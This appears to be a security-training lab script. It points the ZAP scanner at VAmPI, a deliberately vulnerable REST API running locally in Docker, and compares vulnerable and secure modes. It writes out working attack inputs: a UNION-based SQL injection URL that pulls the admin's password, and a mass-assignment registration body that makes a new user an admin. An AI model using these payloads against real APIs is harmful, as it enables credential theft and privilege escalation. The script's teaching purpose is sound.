#!/usr/bin/env bash
# Project 41 - ZAP API scan from an OpenAPI file: ZAP learns every operation of VAmPI (a deliberately
# vulnerable REST API) from its spec and attacks each one. Then: what it found, what it could not see.
set -uo pipefail
HERE="$(cd "$(dirname "$0")" && pwd)"
# shellcheck source=../lib/common.sh
source "$HERE/../lib/common.sh"
need docker jq python3
OUT="$(out_dir "$HERE")"
NET="kbx-lab41"; API="http://vampi:5000"
ZAP_IMAGE="kbx-zap:2.17.1"; CURL_IMAGE="curlimages/curl:8.17.0"
VAMPI_IMAGE="erev0s/vampi@sha256:d3d562f8fc1660767228018cc9f48a26782321a3f142f319b13592061284bd71"  # built 2026-12-09
T0=$(date +%s)

cleanup() { docker rm -f vampi >/dev/null 2>&1; docker network rm "$NET" >/dev/null 2>&1; }
trap cleanup EXIT
vampi() {  # vampi 1|0: start VAmPI in vulnerable (1) or secure (0) mode, with its sample data
  docker rm -f vampi >/dev/null 2>&1
  docker run -d --name vampi --network "$NET" -e vulnerable="$1" "$VAMPI_IMAGE" >/dev/null
  for _ in $(seq 30); do api /createdb >/dev/null 2>&1 && return; sleep 1; done
}
api() { docker run --rm --network "$NET" "$CURL_IMAGE" -sf "$API$1" "${@:2}"; }
api_any() { docker run --rm --network "$NET" "$CURL_IMAGE" -s "$API$1" "${@:2}"; }
zap() {  # zap <report name>
  sed "s#@TARGET@#$API#g; s#@REPORT@#$1.json#" "$HERE/plan.yaml" > "$OUT/plan.yaml"
  # scanner.injectable=19: inject into the query string (1), the body (2) and URL path segments (16).
  docker run --rm --network "$NET" -u "$(id -u):$(id -g)" -e HOME=/tmp -v "$OUT:/zap/wrk" "$ZAP_IMAGE" \
    zap.sh -cmd -dir /tmp/zap-home -config scanner.injectable=19 -autorun /zap/wrk/plan.yaml > "$OUT/$1.log" 2>&1
  note "$(grep -o 'openapi added [0-9]* URLs' "$OUT/$1.log"); active scan $(grep -o 'activeScan finished, time taken: [0-9:]*' "$OUT/$1.log" | awk '{print $NF}')"
  jq -r '.site[0].alerts[] | [(.riskdesc | split(" ")[0]), .pluginid, .name, .instances[0].method, (.instances[0].uri | sub("http://vampi:5000"; ""))] | @tsv' "$OUT/$1.json" |
    awk -F'\t' '{printf "    %-13s %-6s %-50s %s %s\n", $1, $2, substr($3, 1, 50), $4, $5}' | cut -c1-118
}
has_alert() { jqt --arg id "$2" '.site[0].alerts | any(.pluginid == $id)' "$OUT/$1.json"; }
SQLI='/users/v1/x%27%20UNION%20SELECT%201,password,3,username,5%20FROM%20users%20WHERE%20username=%27admin'
EVE='{"username":"eve","password":"eve-12345","email":"eve@example.com","admin":true}'

banner "Project 41 - ZAP API scan from an OpenAPI file" \
       "The scanner learns every operation from the spec and attacks each one; then what it could not see."
fact "VAmPI is a deliberately vulnerable REST API built to test API scanners; vulnerable=0 switches most of its bugs off."
fact "A REST API puts IDs and names in the URL path. ZAP does not inject into path segments by default; this lab turns it on."

step "0. VAmPI and its OpenAPI file"
docker image inspect "$ZAP_IMAGE" >/dev/null 2>&1 || quiet docker build -t "$ZAP_IMAGE" -f "$HERE/../40-zap-baseline-rules/zap.Dockerfile" "$HERE/../40-zap-baseline-rules"
for img in "$VAMPI_IMAGE" "$CURL_IMAGE"; do docker image inspect "$img" >/dev/null 2>&1 || quiet docker pull "$img"; done
docker network create "$NET" >/dev/null 2>&1
vampi 1
api /openapi.json > "$OUT/openapi-as-served.json"
note "$(jq '.paths | length' "$OUT/openapi-as-served.json") paths, $(jq '[.paths[] | keys[]] | length' "$OUT/openapi-as-served.json") operations. The spec's servers entry is $(jq -c '.servers' "$OUT/openapi-as-served.json")."
note "An empty server URL makes ZAP resolve every path against the spec's own URL (/openapi.json/users/v1/...),"
note "so each request misses the API. The lab writes the real server URL into a copy of the spec first."
jq --arg u "$API" '.servers = [{"url": $u}]' "$OUT/openapi-as-served.json" > "$OUT/openapi.json"
jq -r '.paths | to_entries[] | .key as $p | .value | keys[] | "\(ascii_upcase) \($p)"' "$OUT/openapi.json" |
  awk '{line = sprintf("%-7s %-30s", $1, $2); if (NR % 2) printf "      %s", line; else printf "  %s\n", line} END {if (NR % 2) print ""}'
check "VAmPI is up in vulnerable mode" bash -c "docker run --rm --network $NET $CURL_IMAGE -s $API/ | grep -q '\"vulnerable\":1'"

step "1. Import and attack every operation"
zap scan-vulnerable
check "ZAP finds the SQL injection in /users/v1/{username}" has_alert scan-vulnerable 40018

step "2. Prove it, and look at what the report does not say"
note "SQL injection, used to read the admin's password:"
note "  GET /users/v1/x' UNION SELECT 1,password,3,username,5 FROM users WHERE username='admin"
note "  -> $(api_any "$SQLI")"
note "Mass assignment: a new user sends \"admin\": true when registering:"
api_any /users/v1/register -H 'Content-Type: application/json' -d "$EVE" >/dev/null
TOKEN="$(api_any /users/v1/login -H 'Content-Type: application/json' -d '{"username":"eve","password":"eve-12345"}' | jq -r .auth_token)"
note "  -> GET /me as eve: $(api_any /me -H "Authorization: Bearer $TOKEN" | jq -c .data)"
note "Excessive data exposure: GET /users/v1/_debug returns $(api_any /users/v1/_debug | jq '[.users[] | select(.password)] | length') users with their passwords."
note "ZAP reports none of the last two: they are logic flaws, and a scanner does not know who should be admin."
check "the UNION query returns the admin's password" bash -c "docker run --rm --network $NET $CURL_IMAGE -s '$API$SQLI' | grep -q '\"email\": \"admin\"'"
check "eve made herself an admin" bash -c "test \"\$(docker run --rm --network $NET $CURL_IMAGE -s $API/me -H 'Authorization: Bearer $TOKEN' | jq .data.admin)\" = true"

step "3. Secure mode, and the same scan"
vampi 0
zap scan-secure
note "SQL injection: $(api_any "$SQLI")"
api_any /users/v1/register -H 'Content-Type: application/json' -d "$EVE" >/dev/null
TOKEN="$(api_any /users/v1/login -H 'Content-Type: application/json' -d '{"username":"eve","password":"eve-12345"}' | jq -r .auth_token)"
note "Mass assignment: GET /me as eve: $(api_any /me -H "Authorization: Bearer $TOKEN" | jq -c .data)"
note "/users/v1/_debug: HTTP $(docker run --rm --network $NET $CURL_IMAGE -s -o /dev/null -w '%{http_code}' $API/users/v1/_debug); secure mode keeps the debug endpoint. Only removing the route fixes it."
check "the SQL injection alert is gone" bash -c "! jq -e '.site[0].alerts | any(.pluginid == \"40018\")' '$OUT/scan-secure.json' >/dev/null"
check "the admin flag from the request is ignored" bash -c "test \"\$(docker run --rm --network $NET $CURL_IMAGE -s $API/me -H 'Authorization: Bearer $TOKEN' | jq .data.admin)\" = false"

note "finished in $(( $(date +%s) - T0 ))s; ZAP's JSON reports, logs and the corrected spec are in out/"
summary "Project 41 - ZAP API scan"
